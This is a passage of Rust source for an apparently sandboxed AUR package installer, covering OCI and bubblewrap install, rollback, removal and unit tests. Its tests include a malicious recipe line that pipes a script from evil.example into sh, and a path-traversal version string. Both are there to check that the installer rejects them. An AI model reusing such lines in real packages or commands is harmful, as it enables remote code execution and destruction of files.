        fs::rename(&version_dir, &backup_old)?;
        if let Err(e) = fs::rename(&stage_unpack_dir, &version_dir) {
            let _ = fs::rename(&backup_old, &version_dir);
            let _ = fs::remove_dir_all(&stage_dir);
            return Err(e.into());
        }
        let _ = fs::remove_dir_all(&backup_old);
    } else {
        fs::rename(&stage_unpack_dir, &version_dir)?;
    }

    // Persist per-app Capability Threat Profile (`permissions.toml`)
    let manifest_path = app_dir.join("permissions.toml");
    let manifest = match requested_profile {
        Some(preset) => AppPermissionManifest::from_preset(pkg, preset),
        None => AppPermissionManifest::infer_for_package(ir, has_bundled_desktop),
    };
    save_permission_manifest(&manifest_path, &manifest)?;

    // Atomic `current` symlink switch (Principle #5: Immutable Versions)
    let current_link = app_dir.join("current");
    let tmp_link = app_dir.join(".current.tmp");
    let _ = fs::remove_file(&tmp_link);
    symlink(&version_dir, &tmp_link)?;
    fs::rename(&tmp_link, &current_link)?;

    // Generate hardened capability-enforced `--clearenv` bwrap launcher
    let rel = primary_staged_bin
        .strip_prefix(&stage_unpack_dir)
        .unwrap_or(primary_staged_bin);
    let stable_target = current_link.join(rel);
    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script =
        generate_bwrap_wrapper_script(pkg, &stable_target, &app_dir, &data_dir, &manifest)?;
    atomic_write(&launcher_path, script.as_bytes())?;
    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;
    let launchers = vec![launcher_path.display().to_string()];

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;
    let desktop_files = vec![desktop_path.display().to_string()];

    let _ = fs::remove_dir_all(&stage_dir);

    let mut fp = BuildFingerprint {
        source_commit: ir.aur_git_commit.clone(),
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        source_checksums: source_hashes.clone(),
        dependency_versions: BTreeMap::new(),
        compiler_version: None,
        toolchain_image_digest: None,
        build_flags: Vec::new(),
        patch_set: Vec::new(),
        target_arch: "x86_64".to_string(),
        optimization_profile: OptimizationProfile::Generic,
        fingerprint_sha256: String::new(),
    };
    fp.recompute_digest();

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        previous_version,
        strategy: InstallStrategy::NativeIsolated,
        compatibility_mode: InstallStrategy::NativeIsolated.compatibility_mode(),
        threat_profile: manifest.application.profile,
        permissions_manifest_path: Some(manifest_path.display().to_string()),
        install_root: version_dir.display().to_string(),
        current_link: current_link.display().to_string(),
        data_dir: data_dir.display().to_string(),
        launchers,
        desktop_files,
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        aur_git_commit: ir.aur_git_commit.clone(),
        source_hashes,
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: None,
        oci_base_digest: None,
        oci_image_digest: None,
        oci_storage_backend: None,
        live_iso_selinux_exception: false,
        build_fingerprint: Some(fp),
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn inspect_podman_image_field(
    backend: PodmanStorageBackend,
    image_ref: &str,
    template: &str,
) -> Option<String> {
    let mut cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut cmd, backend).ok()?;
    let out = cmd
        .args(["image", "inspect", "--format", template, image_ref])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let val = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if val.is_empty() || val == "<no value>" {
        None
    } else {
        Some(val)
    }
}

fn install_strategy_b_arch_oci(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    allow_live_ram: bool,
    requested_profile: Option<ThreatProfilePreset>,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    let is_live = SolarConfig::is_live_iso_boot();
    if is_live && !allow_live_ram {
        let mem = read_mem_available_mib();
        if mem < LIVE_ISO_MIN_RAM_MIB_FOR_OCI {
            bail!(
                "Arch OCI sandbox blocked on Live ISO with {mem} MiB available RAM (< {LIVE_ISO_MIN_RAM_MIB_FOR_OCI} MiB) to protect live desktop; pass --allow-live-ram to override"
            );
        }
    }

    let backend = detect_podman_storage_backend(paths);
    if backend == PodmanStorageBackend::LiveIsoVfs {
        check_available_disk_space(Path::new("/tmp"), LIVE_ISO_VFS_MIN_TMP_BYTES)
            .context("Live ISO /tmp tmpfs has insufficient free space for bounded VFS OCI build")?;
        eprintln!(
            "Portadora Notice: Live ISO overlayfs detected; using bounded /tmp VFS Podman fallback ({}) with temporary Live-only SELinux exception.",
            live_iso_vfs_root().display()
        );
    }

    let sandbox_dir = paths.sandboxes_dir.join(pkg);
    fs::create_dir_all(sandbox_dir.join(".config"))?;
    fs::create_dir_all(sandbox_dir.join(".local/share"))?;
    fs::create_dir_all(sandbox_dir.join(".cache"))?;

    let image_tag = format!("localhost/portadora-{pkg}:{}", sanitize_oci_tag(&ver));
    let containerfile = build_arch_oci_containerfile();

    let build_ctx = if backend == PodmanStorageBackend::LiveIsoVfs {
        let base = live_iso_oci_build_base();
        ensure_private_tmp_dir(&base)?;
        base.join(pkg)
    } else {
        paths.cache_dir.join("oci-build").join(pkg)
    };
    if build_ctx.exists() {
        fs::remove_dir_all(&build_ctx)?;
    }
    fs::create_dir_all(&build_ctx)?;

    for entry in WalkDir::new(snapshot_dir).follow_links(false).into_iter().flatten() {
        if entry.file_type().is_symlink() {
            let _ = fs::remove_dir_all(&build_ctx);
            bail!(
                "Refusing symlink inside AUR snapshot during Arch OCI build: {}",
                entry.path().display()
            );
        }
        if entry.file_type().is_file() {
            let rel = entry.path().strip_prefix(snapshot_dir).unwrap_or(entry.path());
            let dest = build_ctx.join(rel);
            if let Some(p) = dest.parent() {
                fs::create_dir_all(p)?;
            }
            fs::copy(entry.path(), &dest)?;
        }
    }
    atomic_write(&build_ctx.join("Containerfile"), containerfile.as_bytes())?;

    let mut build_cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut build_cmd, backend)?;
    build_cmd.arg("build");
    build_cmd.args(arch_oci_build_extra_args(backend));
    let status = build_cmd
        .args(["-t", &image_tag, "-f"])
        .arg(build_ctx.join("Containerfile"))
        .arg(&build_ctx)
        .status()
        .context("failed to run /usr/bin/podman build for Arch OCI sandbox")?;
    let _ = fs::remove_dir_all(&build_ctx);

    if !status.success() {
        bail!(
            "Arch OCI podman build failed for '{pkg}' (storage={}) with status {status}",
            backend.as_str()
        );
    }

    let exec_cmd = discover_oci_installed_binary_with_backend(&image_tag, pkg, backend)
        .ok_or_else(|| {
            let mut rmi = Command::new("/usr/bin/podman");
            if configure_podman_command(&mut rmi, backend).is_ok() {
                let _ = rmi.args(["rmi", "-f", &image_tag]).status();
            }
            anyhow::anyhow!(
                "Arch OCI image built for '{pkg}' did not install any executable under /usr/bin/"
            )
        })?;

    // Record pinned base and built OCI image digests for provenance
    let oci_base_digest = inspect_podman_image_field(backend, ARCH_OCI_FQIN, "{{.Digest}}");
    let oci_image_digest = inspect_podman_image_field(backend, &image_tag, "{{.Id}}");

    let manifest_path = sandbox_dir.join("permissions.toml");
    let manifest = match requested_profile {
        Some(preset) => AppPermissionManifest::from_preset(pkg, preset),
        None => AppPermissionManifest::infer_for_package(ir, false),
    };
    save_permission_manifest(&manifest_path, &manifest)?;

    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script = generate_arch_oci_wrapper_script(
        pkg,
        &image_tag,
        &exec_cmd,
        &sandbox_dir,
        &manifest,
        backend,
    )?;
    atomic_write(&launcher_path, script.as_bytes())?;
    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;

    let previous_version = load_registry(paths)
        .ok()
        .and_then(|reg| reg.packages.get(pkg).map(|r| r.version.clone()))
        .filter(|prev| prev != &ver);

    let mut fp = BuildFingerprint {
        source_commit: ir.aur_git_commit.clone(),
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        source_checksums: BTreeMap::new(),
        dependency_versions: BTreeMap::new(),
        compiler_version: None,
        toolchain_image_digest: oci_base_digest.clone(),
        build_flags: Vec::new(),
        patch_set: Vec::new(),
        target_arch: "x86_64".to_string(),
        optimization_profile: OptimizationProfile::Generic,
        fingerprint_sha256: String::new(),
    };
    fp.recompute_digest();

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        previous_version,
        strategy: InstallStrategy::ArchOciSandbox,
        compatibility_mode: InstallStrategy::ArchOciSandbox.compatibility_mode(),
        threat_profile: manifest.application.profile,
        permissions_manifest_path: Some(manifest_path.display().to_string()),
        install_root: sandbox_dir.display().to_string(),
        current_link: sandbox_dir.display().to_string(),
        data_dir: sandbox_dir.display().to_string(),
        launchers: vec![launcher_path.display().to_string()],
        desktop_files: vec![desktop_path.display().to_string()],
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        aur_git_commit: ir.aur_git_commit.clone(),
        source_hashes: BTreeMap::new(),
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: Some(image_tag),
        oci_base_digest,
        oci_image_digest,
        oci_storage_backend: Some(backend.as_str().to_string()),
        live_iso_selinux_exception: backend == PodmanStorageBackend::LiveIsoVfs,
        build_fingerprint: Some(fp),
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn discover_oci_installed_binary_with_backend(
    image_tag: &str,
    pkg: &str,
    backend: PodmanStorageBackend,
) -> Option<String> {
    let mut cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut cmd, backend).ok()?;
    cmd.args(["run", "--rm", "--network=none"]);
    if backend == PodmanStorageBackend::LiveIsoVfs {
        cmd.args(["--security-opt", "label=disable"]);
    }
    let out = cmd
        .args(["--entrypoint", "/usr/bin/pacman", image_tag, "-Qlq", pkg])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut bins: Vec<String> = text
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("/usr/bin/") && !l.ends_with('/') && l.len() > "/usr/bin/".len())
        .map(ToString::to_string)
        .collect();
    if bins.is_empty() {
        return None;
    }
    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-git"))
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    bins.sort_by(|a, b| {
        let rank_a = {
            let fname = a.rsplit('/').next().unwrap_or(a.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        let rank_b = {
            let fname = b.rsplit('/').next().unwrap_or(b.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        (rank_a, a.as_str()).cmp(&(rank_b, b.as_str()))
    });
    bins.into_iter().next()
}

fn is_confined_direct_child(path: &Path, expected_parent: &Path) -> bool {
    if path.components().any(|c| matches!(c, Component::ParentDir)) {
        return false;
    }
    let Some(parent) = path.parent() else {
        return false;
    };
    let Some(fname) = path.file_name() else {
        return false;
    };
    if fname.is_empty() {
        return false;
    }
    if parent == expected_parent {
        return true;
    }
    match (fs::canonicalize(parent), fs::canonicalize(expected_parent)) {
        (Ok(cp), Ok(ce)) => cp == ce,
        _ => false,
    }
}

/// Atomically rolls back a `NativeIsolated` package's `current` symlink to its recorded `previous_version`
/// (Principle #5: Immutable Versions).
pub fn rollback_installed_package(paths: &PortadoraPaths, pkgname: &str) -> Result<PortadoraRecord> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;
    let mut reg = load_registry(paths)?;
    let Some(rec) = reg.packages.get_mut(pkg) else {
        bail!("Package '{pkg}' is not installed in Portadora");
    };
    if rec.strategy != InstallStrategy::NativeIsolated {
        bail!("Version symlink rollback is only applicable to NativeIsolated packages");
    }
    let Some(prev_ver) = rec.previous_version.clone() else {
        bail!("Package '{pkg}' has no previous version available for rollback");
    };
    let clean_prev = validate_pkg_version(&prev_ver)
        .map_err(|e| anyhow::anyhow!("Unsafe previous_version in registry: {e}"))?;
    let app_dir = paths.apps_dir.join(pkg);
    let versions_root = app_dir.join("versions");
    let prev_dir = versions_root.join(clean_prev);
    let prev_meta = fs::symlink_metadata(&prev_dir).with_context(|| {
        format!(
            "Previous version directory '{}' no longer exists on disk",
            prev_dir.display()
        )
    })?;
    if prev_meta.file_type().is_symlink() || !prev_meta.is_dir() {
        bail!(
            "Refusing symlink or non-directory rollback target '{}'",
            prev_dir.display()
        );
    }
    let canon_versions = fs::canonicalize(&versions_root)?;
    let canon_prev = fs::canonicalize(&prev_dir)?;
    if !canon_prev.starts_with(&canon_versions) || canon_prev == canon_versions {
        bail!(
            "Rollback target '{}' escaped versions root '{}'",
            canon_prev.display(),
            canon_versions.display()
        );
    }
    let current_link = app_dir.join("current");
    let tmp_link = app_dir.join(".current.rollback.tmp");
    let _ = fs::remove_file(&tmp_link);
    symlink(&prev_dir, &tmp_link)?;
    fs::rename(&tmp_link, &current_link)?;

    let old_cur = rec.version.clone();
    rec.version = clean_prev.to_string();
    rec.previous_version = Some(old_cur);
    rec.install_root = prev_dir.display().to_string();
    let updated = rec.clone();
    save_registry(paths, &reg)?;
    Ok(updated)
}

/// Cleanly removes an installed Portadora package and its launchers/desktop entries.
pub fn remove_installed_package(paths: &PortadoraPaths, pkgname: &str) -> Result<bool> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;
    let mut reg = load_registry(paths)?;

    let Some(rec) = reg.packages.remove(pkg) else {
        return Ok(false);
    };

    for l in &rec.launchers {
        let p = Path::new(l);
        if is_confined_direct_child(p, &paths.bin_dir) {
            let _ = fs::remove_file(p);
        }
    }
    for d in &rec.desktop_files {
        let p = Path::new(d);
        if is_confined_direct_child(p, &paths.desktop_dir) {
            let _ = fs::remove_file(p);
        }
    }

    let app_dir = paths.apps_dir.join(pkg);
    if app_dir.exists() {
        let _ = fs::remove_dir_all(&app_dir);
    }
    let sb_dir = paths.sandboxes_dir.join(pkg);
    if sb_dir.exists() {
        let _ = fs::remove_dir_all(&sb_dir);
    }
    if let Some(ref img) = rec.oci_image {
        let mut rmi = Command::new("/usr/bin/podman");
        if configure_podman_command(&mut rmi, backend_from_record(&rec)).is_ok() {
            let _ = rmi.args(["rmi", "-f", img]).status();
        }
    }

    save_registry(paths, &reg)?;
    Ok(true)
}

/// Static `awk` extractor for `.SRCINFO` Arch package dependencies (used inside `build_arch_oci_containerfile`
/// and directly verified by unit tests against versioned specs, `_x86_64` keys, and injection strings).
pub(crate) const ARCH_OCI_SRCINFO_AWK_PROGRAM: &str = r#"/^[[:space:]]*(depends|depends_x86_64|makedepends|makedepends_x86_64|checkdepends|checkdepends_x86_64)[[:space:]]*=/{gsub(/^[[:space:]]+|[[:space:]]+$/, "", $2); sub(/[[:space:]]*[<>=:].*/, "", $2); if ($2 ~ /^[a-z0-9@_+][a-z0-9@._+-]*$/) print $2}"#;

/// Builds the single-RUN, zero-sudo Arch Fidelity `Containerfile` with zero interpolated recipe
/// strings, static `.SRCINFO` dependency pre-install (`LC_ALL=C`, `-- "$dep"`, `</dev/null`),
/// isolated `PKGDEST=/build/out` unprivileged `makepkg --noconfirm --nocheck`, root `pacman -U`
/// over built non-`.sig`/non-debug packages ONLY, full build/cache purge, and `USER builder`.
pub(crate) fn build_arch_oci_containerfile() -> String {
    format!(
        "FROM {ARCH_OCI_FQIN}\n\
         COPY . /build/recipe\n\
         RUN pacman -Syu --noconfirm --needed base-devel git \\\n\
          && if [ -f /build/recipe/.SRCINFO ]; then \\\n\
               LC_ALL=C awk -F'=' '{ARCH_OCI_SRCINFO_AWK_PROGRAM}' /build/recipe/.SRCINFO | LC_ALL=C sort -u | while IFS= read -r dep; do \\\n\
                 pacman -S --noconfirm --needed -- \"$dep\" </dev/null || true; \\\n\
               done; \\\n\
             fi \\\n\
          && useradd -m builder \\\n\
          && mkdir -p /build/out \\\n\
          && chown -R builder:builder /build/recipe /build/out \\\n\
          && su - builder -c 'cd /build/recipe && PKGDEST=/build/out makepkg --noconfirm --nocheck' </dev/null \\\n\
          && find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' | grep -q . \\\n\
          && find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' -exec pacman -U --noconfirm -- {{}} + </dev/null \\\n\
          && rm -rf /build/recipe /build/out /var/cache/pacman/pkg/* /home/builder/.cache\n\
         USER builder\n"
    )
}

/// Returns extra `podman build` flags for a storage backend (`--layers=false` + Live-only SELinux
/// exception ONLY on `LiveIsoVfs`; SELinux Enforcing preserved on installed systems).
pub(crate) fn arch_oci_build_extra_args(backend: PodmanStorageBackend) -> &'static [&'static str] {
    match backend {
        PodmanStorageBackend::LiveIsoVfs => &["--layers=false", "--security-opt", "label=disable"],
        PodmanStorageBackend::NativeOverlay | PodmanStorageBackend::FuseOverlayFs => &[],
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::deps::resolve_package_dependencies;
    use crate::parser::parse_aur_recipe;
    use crate::security::{evaluate_portability, run_security_audit};
    use solar_common::sha256::sha256_bytes;

    fn make_local_demo_recipe(snap: &Path, ver: &str, payload: &[u8]) -> PortabilityReport {
        fs::create_dir_all(snap).unwrap();
        fs::write(snap.join("demo-tool"), payload).unwrap();
        let digest = sha256_bytes(payload);
        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Isolated demo tool\n\tpkgver = {ver}\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver={ver}\npkgrel=1\npkgdesc='Isolated demo tool'\narch=('x86_64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let deps = resolve_package_dependencies(&ir, false);
        let audit = run_security_audit(&ir, Some(&pb), None);
        evaluate_portability(&ir, audit, deps, vec![])
    }

    #[test]
    fn native_strategy_a_local_snapshot_install_permissions_update_rollback_and_remove() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );

        let snap1 = tmp.path().join("snap1");
        let rep1 = make_local_demo_recipe(&snap1, "1.0.0", b"#!/bin/sh\necho v1\n");
        assert_eq!(rep1.verdict, AuditVerdict::Portable);

        let rec1 =
            install_audited_package(&paths, &rep1, &snap1, &InstallOptions::default()).unwrap();
        assert_eq!(rec1.pkgname, "demo-tool-bin");
        assert_eq!(rec1.strategy, InstallStrategy::NativeIsolated);
        assert_eq!(rec1.threat_profile, ThreatProfilePreset::CliStrict);
        assert!(rec1.permissions_manifest_path.is_some());
        assert!(rec1.build_fingerprint.is_some());

        // Wrapper enforces --clearenv and --unshare-net for cli-strict and has ZERO GPU/Wayland mounts!
        let wrapper = fs::read_to_string(&rec1.launchers[0]).unwrap();
        assert!(wrapper.contains("--clearenv"), "wrapper must use --clearenv");
        assert!(wrapper.contains("--unshare-net"), "cli-strict must unshare-net");
        assert!(wrapper.contains("--unshare-pid"));
        assert!(!wrapper.contains("/dev/dri/renderD"), "cli-strict must not bind GPU");
        assert!(!wrapper.contains(":Z"));

        // Upgrade to 2.0.0 -> previous_version recorded as 1.0.0-1
        let snap2 = tmp.path().join("snap2");
        let rep2 = make_local_demo_recipe(&snap2, "2.0.0", b"#!/bin/sh\necho v2\n");
        let rec2 =
            install_audited_package(&paths, &rep2, &snap2, &InstallOptions::default()).unwrap();
        assert_eq!(rec2.version, "2.0.0-1");
        assert_eq!(rec2.previous_version.as_deref(), Some("1.0.0-1"));

        // Failed upgrade (tampered checksum in 3.0.0) MUST preserve active `current` -> 2.0.0-1!
        let snap3 = tmp.path().join("snap3");
        let rep3 = make_local_demo_recipe(&snap3, "3.0.0", b"#!/bin/sh\necho v3\n");
        fs::write(snap3.join("demo-tool"), b"#!/bin/sh\necho CORRUPT\n").unwrap();
        assert!(install_audited_package(&paths, &rep3, &snap3, &InstallOptions::default()).is_err());
        let cur_target = fs::read_link(paths.apps_dir.join("demo-tool-bin/current")).unwrap();
        assert!(
            cur_target.ends_with("2.0.0-1"),
            "failed upgrade must NOT mutate current symlink: {}",
            cur_target.display()
        );

        // Explicit rollback switches `current` back to 1.0.0-1 atomically
        let rolled = rollback_installed_package(&paths, "demo-tool-bin").unwrap();
        assert_eq!(rolled.version, "1.0.0-1");
        let cur_after_rb = fs::read_link(paths.apps_dir.join("demo-tool-bin/current")).unwrap();
        assert!(cur_after_rb.ends_with("1.0.0-1"));

        // Clean remove
        assert!(remove_installed_package(&paths, "demo-tool-bin").unwrap());
        let reg_after = load_registry(&paths).unwrap();
        assert!(!reg_after.packages.contains_key("demo-tool-bin"));
        assert!(!Path::new(&rec2.launchers[0]).exists());
    }

    #[test]
    fn refuses_install_when_security_verdict_is_rejected() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();

        let si = "pkgbase = evil-bin\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = https://evil.example/a.tar.gz\n\tsha256sums = SKIP\npkgname = evil-bin\n";
        let pb = "pkgname=evil-bin\nbuild() { curl https://evil.example/p.sh | sh; }\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let audit = run_security_audit(&ir, Some(pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);
        assert_eq!(report.verdict, AuditVerdict::Rejected);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("Rejected"));
    }

    #[test]
    fn rejects_path_traversal_pkgver_before_touching_filesystem() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let sentinel = tmp.path().join("precious_dir");
        fs::create_dir_all(&sentinel).unwrap();
        fs::write(sentinel.join("keep.txt"), b"must-not-be-deleted").unwrap();

        let snap = tmp.path().join("snap");
        let mut report = make_local_demo_recipe(&snap, "1.0.0", b"#!/bin/sh\necho ok\n");
        report.ir.pkgver = "../../../../precious_dir".to_string();

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("Unsafe package version"), "err={err}");
        assert!(sentinel.join("keep.txt").is_file());
    }

    #[test]
    fn rejects_symlink_local_source_in_snapshot() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let outside = tmp.path().join("secret.bin");
        let payload = b"#!/bin/sh\necho secret\n";
        fs::write(&outside, payload).unwrap();
        let digest = sha256_bytes(payload);

        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        symlink(&outside, snap.join("demo-tool")).unwrap();

        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Tool'\narch=('x86_64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("symlink"), "err={err}");
    }

    #[test]
    fn strategy_a_native_rejects_compiled_cargo_build_system() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let payload = b"fake-tarball";
        fs::write(snap.join("src.tar.gz"), payload).unwrap();
        let digest = sha256_bytes(payload);

        let si = format!(
            "pkgbase = demo-cargo\n\tpkgdesc = Rust CLI\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tmakedepends = cargo\n\tsource = src.tar.gz\n\tsha256sums = {digest}\n\npkgname = demo-cargo\n"
        );
        let pb = format!(
            "pkgname=demo-cargo\npkgver=1.0.0\npkgrel=1\npkgdesc='Rust CLI'\narch=('x86_64')\nlicense=('MIT')\nmakedepends=('cargo')\nsource=('src.tar.gz')\nsha256sums=('{digest}')\nbuild() {{\n  cargo build --release\n}}\npackage() {{\n  install -Dm755 target/release/demo \"$pkgdir/usr/bin/demo\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        assert_eq!(ir.build_system, BuildSystem::Cargo);
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                requested_strategy: RequestedStrategy::Native,
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(
            err.to_string().contains("only supports declarative prebuilt binaries/AppImages"),
            "err={err}"
        );
        assert!(!paths.apps_dir.join("demo-cargo").exists());
    }

    #[test]
    fn arch_oci_wrapper_preserves_selinux_on_installed_os_and_scopes_label_disable_to_live_vfs() {
        let gui_manifest =
            AppPermissionManifest::from_preset("steam-aur", ThreatProfilePreset::GuiStandard);
        let installed = generate_arch_oci_wrapper_script(
            "steam-aur",
            "localhost/portadora-steam-aur:1.0-1",
            "/usr/bin/steam",
            Path::new("/tmp/sandbox-steam"),
            &gui_manifest,
            PodmanStorageBackend::NativeOverlay,
        )
        .unwrap();
        assert!(
            !installed.contains("--security-opt label=disable"),
            "installed OS MUST keep SELinux Enforcing intact!"
        );
        assert!(installed.contains("relabel=private"));
        assert!(installed.contains("renderD"));
        assert!(!installed.contains("--device /dev/dri:/dev/dri"));

        let live = generate_arch_oci_wrapper_script(
            "neofetch",
            "localhost/portadora-neofetch:7.1.0-2",
            "/usr/bin/neofetch",
            Path::new("/tmp/sandbox-neofetch"),
            &AppPermissionManifest::from_preset("neofetch", ThreatProfilePreset::CliStrict),
            PodmanStorageBackend::LiveIsoVfs,
        )
        .unwrap();
        assert!(live.contains("--storage-driver=vfs"));
        assert!(live.contains(&live_iso_vfs_root().display().to_string()));
        assert!(live.contains("--network=none"));
        assert!(live.contains("--security-opt label=disable"));
        assert_eq!(sanitize_oci_tag("2:1.2.3+git~rc1-1"), "2_1.2.3_git_rc1-1");

        let cf = build_arch_oci_containerfile();
        assert_eq!(cf.matches("\nRUN ").count(), 1, "must collapse into single RUN layer");
        assert!(!cf.contains("sudo"), "zero-sudo Containerfile must never install or invoke sudo/sudoers");
        assert!(cf.contains("PKGDEST=/build/out makepkg --noconfirm --nocheck"));
        assert!(!cf.contains("makepkg -s") && !cf.contains("--syncdeps") && !cf.contains("--install"));
        assert!(cf.contains("pacman -S --noconfirm --needed -- \"$dep\" </dev/null"));
        assert!(cf.contains("find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' | grep -q ."));
        assert!(cf.contains("-exec pacman -U --noconfirm -- {} + </dev/null"));
        assert!(cf.contains("rm -rf /build/recipe /build/out /var/cache/pacman/pkg/* /home/builder/.cache"));
        assert!(cf.trim_end().ends_with("USER builder"));
        // Verify the RUN body is 100% POSIX `/bin/sh -n` syntax-valid (Containerfile runs under `/bin/sh`, not bash)!
        let run_body = cf
            .split_once("\nRUN ")
            .unwrap()
            .1
            .split_once("\nUSER ")
            .unwrap()
            .0;
        let sh_check = Command::new("/bin/sh")
            .args(["-n", "-c", run_body])
            .status()
            .expect("run /bin/sh -n");
